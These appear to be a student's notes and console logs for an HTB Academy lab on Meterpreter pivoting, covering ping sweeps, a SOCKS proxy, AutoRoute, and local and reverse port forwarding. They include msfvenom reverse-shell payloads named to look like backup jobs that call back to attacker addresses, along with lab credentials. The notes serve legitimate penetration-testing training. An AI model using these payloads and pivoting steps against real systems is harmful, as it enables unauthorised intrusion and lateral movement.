Meterpreter Tunneling & Port Forwarding

HTB Academy CPTS path, module notes for Ebenezer (Pivoting, Tunneling, and Port Forwarding)

The Idea

When you have a Meterpreter session on the pivot host (Ubuntu server), you don't need SSH port forwarding at all — Meterpreter can do tunneling, routing, and port forwarding on its own, while keeping Meterpreter's conveniences (post modules, etc).

1. Getting a Meterpreter Shell on the Pivot
Create the Linux payload
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=10.10.14.18 -f elf -o backupjob LPORT=8080
Start the listener
use exploit/multi/handler
set lhost 0.0.0.0
set lport 8080
set payload linux/x64/meterpreter/reverse_tcp
run
Execute on the pivot
chmod +x backupjob
./backupjob

Copy the payload over via SSH first, then run it to land a Meterpreter session (e.g. session opens 10.10.14.18:8080 -> 10.129.202.64:...).

2. Ping Sweeping Through the Pivot

Goal: discover live hosts on 172.16.5.0/23 from the Ubuntu pivot, assuming ICMP is allowed.

Meterpreter's built-in module
run post/multi/gather/ping_sweep RHOSTS=172.16.5.0/23
Manual for-loop alternatives (useful if you're on a raw shell, not Meterpreter)
Target OS	One-liner
Linux pivot	for i in {1..254} ;do (ping -c 1 172.16.5.$i | grep "bytes from" &) ;done
Windows CMD	for /L %i in (1 1 254) do ping 172.16.5.%i -n 1 -w 100 | find "Reply"
PowerShell	1..254 | % {"172.16.5.$($_): $(Test-Connection -count 1 -comp 172.16.5.$($_) -quiet)"}

Note: A ping sweep can miss replies on the first pass while the ARP cache builds — run it at least twice. If a firewall blocks ICMP, fall back to a TCP scan with Nmap instead.

3. Metasploit's SOCKS Proxy (no SSH needed)

Instead of SSH dynamic forwarding, Metasploit's socks_proxy auxiliary module gives the same capability over the Meterpreter session.

Configure the SOCKS proxy
use auxiliary/server/socks_proxy
set SRVPORT 9050
set SRVHOST 0.0.0.0
set version 4a
run

Check it's running with jobs.

Point proxychains at it

Add to /etc/proxychains.conf:

socks4  127.0.0.1 9050

(Use socks5 instead of socks4 if the SOCKS server version differs.)

4. Adding Routes with AutoRoute

proxychains traffic still needs a route to the target subnet through the Meterpreter session.

Option A: post module
use post/multi/manage/autoroute
set SESSION 1
set SUBNET 172.16.5.0
run
Option B: from inside Meterpreter
run autoroute -s 172.16.5.0/23

(Deprecated in favor of the post module, but still works.)

Verify active routes
run autoroute -p

Shows the routing table with subnet, netmask, and which session is the gateway.

Test it
proxychains nmap 172.16.5.19 -p3389 -sT -v -Pn

Confirms the route + SOCKS proxy work together to reach the target network.

5. Meterpreter's portfwd Module (Local Forwarding)

Meterpreter can do local port forwarding directly, no SSH -L needed.

Key portfwd options
Flag	Meaning
-l	Local port to listen on (forward) / local port to connect to (reverse)
-L	Local host to listen on (optional)
-p	Remote port to connect to (forward) / remote port to listen on (reverse)
-r	Remote host to connect to
-R	Indicates a reverse port forward
-i	Index of a forward entry (see list)
Create a local TCP relay
portfwd add -l 3300 -p 3389 -r 172.16.5.19

Starts a listener on the attack host's local port 3300, forwarding all traffic to 172.16.5.19:3389 through the Meterpreter session.

Use it
xfreerdp /v:localhost:3300 /u:victor /p:pass@123

Confirm the session with:

netstat -antp

(Useful defensively too — netstat reveals established sessions on a host you suspect is compromised.)

6. Meterpreter Reverse Port Forwarding

Same idea as SSH -R, but done through Meterpreter's portfwd -R.

Scenario

Listen on a new port on the attack host, and have the Ubuntu pivot forward any incoming connections on its port 1234 back to that listener.

Set the reverse forward rule
portfwd add -R -l 8081 -p 1234 -L 10.10.14.18

Forwards connections arriving on the Ubuntu server's port 1234 to the attack host's local port 8081.

Background the session and start the new listener
bg
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LPORT 8081
set LHOST 0.0.0.0
run
Generate the Windows payload pointed at the pivot
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=172.16.5.129 -f exe -o backupscript.exe LPORT=1234

LHOST is the pivot's internal IP (172.16.5.129), since that's what Windows A can actually reach.

Result

Running the payload on Windows connects to the Ubuntu server on 1234, which forwards it to the attack host's listener on 8081, completing a Meterpreter session pivoted through the Ubuntu server.

Quick Command Reference
Command	Purpose
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=<ip> LPORT=<port> -f elf -o <file>	Build Linux Meterpreter payload for the pivot
run post/multi/gather/ping_sweep RHOSTS=<subnet>	Ping sweep via Meterpreter
use auxiliary/server/socks_proxy + set SRVPORT/SRVHOST/version + run	Start Metasploit's own SOCKS proxy
use post/multi/manage/autoroute + set SESSION/SUBNET + run	Add a route through a session
run autoroute -s <subnet>	Add a route from inside Meterpreter
run autoroute -p	List active routes
portfwd add -l <local_port> -p <remote_port> -r <remote_host>	Local forward via Meterpreter
portfwd add -R -l <attack_port> -p <pivot_port> -L <attack_ip>	Reverse forward via Meterpreter
Key Takeaways
A Meterpreter session on the pivot replaces the need for SSH forwarding entirely — it has its own local forward, reverse forward, routing, and SOCKS proxy capabilities.
AutoRoute is the Metasploit equivalent of adding a route so other modules/proxychains can reach a pivoted subnet.
Metasploit's socks_proxy + proxychains mirrors SSH -D dynamic forwarding, but routed through the Meterpreter session instead of SSH.
portfwd add (forward) and portfwd add -R (reverse) mirror SSH's -L and -R, but run entirely inside Meterpreter.
When generating a payload meant to call back through a pivot, point LHOST at the pivot's IP, not the attack host's.
Ping sweeps can fail on the first pass due to ARP cache timing — repeat them, and fall back to Nmap TCP scans if ICMP is blocked.
My Notes / To Work On

Question 1
What two IP addresses can be discovered when attempting a ping sweep from the Ubuntu pivot host? (Format: x.x.x.x,x.x.x.x)
>  msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=10.10.17.56 -f elf -o backupjob LPORT=8080

> ssh ubuntu@10.129.202.64
> scp backupjob ubuntu@10.129.202.64:~/
> msfconsole
> msf > use exploit/multi/handler
[*] Using configured payload generic/shell_reverse_tcp
msf exploit(multi/handler) > set lhost 0.0.0.0
lhost => 0.0.0.0
msf exploit(multi/handler) > set lport 8080
lport => 8080
msf exploit(multi/handler) > set payload linux/x64/meterpreter/reverse_tcp
payload => linux/x64/meterpreter/reverse_tcp
msf exploit(multi/handler) > run

Then excuse the payload on the pivot host
ubuntu@WEB01:~$ chmod +x backupjob 
ubuntu@WEB01:~$ ./backupjob 

At the meterpreter
meterpreter > run post/multi/gather/ping_sweep RHOSTS=172.16.5.0/23
[*] Performing ping sweep for IP range 172.16.5.0/23
[+] 	172.16.5.19 host found
[+] 	172.16.5.129 host found
meterpreter > 
OR
meterpreter > shell
Process 3686 created.
Channel 513 created.

pwd
/home/ubuntu
for i in {1..254} ;do (ping -c 1 172.16.5.$i | grep "bytes from" &) ;done

Answer : 172.16.5.19,172.16.5.129

Question 2
Which of the routes that AutoRoute adds allows 172.16.5.19 to be reachable from the attack host? (Format: x.x.x.x/x.x.x.x)

continue from previous question
meterpreter > bg
[*] Backgrounding session 1...

Configuring MSF's SOCKS Proxy:
msf exploit(multi/handler) >  use auxiliary/server/socks_proxy
msf auxiliary(server/socks_proxy) > set SRVPORT 9050
SRVPORT => 9050
msf auxiliary(server/socks_proxy) > set SRVHOST 0.0.0.0
SRVHOST => 0.0.0.0
msf auxiliary(server/socks_proxy) > set version 4a
version => 4a
msf auxiliary(server/socks_proxy) > run
[*] Auxiliary module running as background job 0.

[*] Starting the SOCKS proxy server
msf auxiliary(server/socks_proxy) > options
msf auxiliary(server/socks_proxy) > jobs
Id  Name                           Payload  Payload opts
  --  ----                           -------  ------------
  0   Auxiliary: server/socks_proxy

this must be in the proxychains.conf 
socks4  127.0.0.1 9050

Creating Routes with AutoRoute
msf auxiliary(server/socks_proxy) >  use post/multi/manage/autoroute
msf post(multi/manage/autoroute) > set SESSION 1
SESSION => 1
msf post(multi/manage/autoroute) > set SUBNET 172.16.5.0
SUBNET => 172.16.5.0
msf post(multi/manage/autoroute) > run
[*] Running module against WEB01 (10.129.202.64)
[*] Searching for subnets to autoroute.
[+] Route added to subnet 10.129.0.0/255.255.0.0 from host's routing table.
[+] Route added to subnet 172.16.4.0/255.255.254.0 from host's routing table.
[*] Post module execution completed
msf post(multi/manage/autoroute) > 

Answer : 172.16.4.0/255.255.254.0

PRACTICE
It is also possible to add routes with autoroute by running autoroute from the Meterpreter session.

meterpreter > run autoroute -p
[!] Meterpreter scripts are deprecated. Try post/multi/manage/autoroute.
[!] Example: run post/multi/manage/autoroute OPTION=value [...]

Active Routing Table
====================

   Subnet             Netmask            Gateway
   ------             -------            -------
   10.129.0.0         255.255.0.0        Session 1
   172.16.4.0         255.255.254.0      Session 1

meterpreter > run autoroute -s 172.16.5.0/23
[!] Meterpreter scripts are deprecated. Try post/multi/manage/autoroute.
[!] Example: run post/multi/manage/autoroute OPTION=value [...]
[*] Adding a route to 172.16.5.0/255.255.254.0...
[+] Added route to 172.16.5.0/255.255.254.0 via 10.129.202.64
[*] Use the -p option to list all active routes
meterpreter > 

Testing Proxy & Routing Functionality
>  proxychains nmap 172.16.5.19 -p3389 -sT -v -Pn
PORT     STATE SERVICE
3389/tcp open  ms-wbt-server

Port Forwarding
meterpreter >  portfwd add -l 3300 -p 3389 -r 172.16.5.19
WARNING:  database "msf" has a collation version mismatch
DETAIL:  The database was created using collation version 2.41, but the operating system provides version 2.43.
HINT:  Rebuild all objects in this database that use the default collation and run ALTER DATABASE msf REFRESH COLLATION VERSION, or build PostgreSQL with the right library version.
[*] Forward TCP relay created: (local) :3300 -> (remote) 172.16.5.19:3389
> xfreerdp3 /v:localhost:3300 /u:victor /p:pass@123
(But it didn't work)

Meterpreter Reverse Port Forwarding
meterpreter > portfwd add -R -l 8081 -p 1234 -L 10.10.14.18
meterpreter > bg
[*] Backgrounding session 2...
msf exploit(multi/handler) > set payload windows/x64/meterpreter/reverse_tcp
payload => windows/x64/meterpreter/reverse_tcp
msf exploit(multi/handler) > set LPORT 8081 
LPORT => 8081
msf exploit(multi/handler) > set LHOST 0.0.0.0 
LHOST => 0.0.0.0
msf exploit(multi/handler) > run
[*] Started reverse TCP handler on 0.0.0.0:8081 



> ssh -D 9051 ubuntu@10.129.244.176
> proxychains4 xfreerdp3 /v:172.16.5.19 /u:victor  /p:'pass@123'
> msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=172.16.5.129 -f exe -o backupscript.exe LPORT=1234
I copied the payload to the windows
then execute it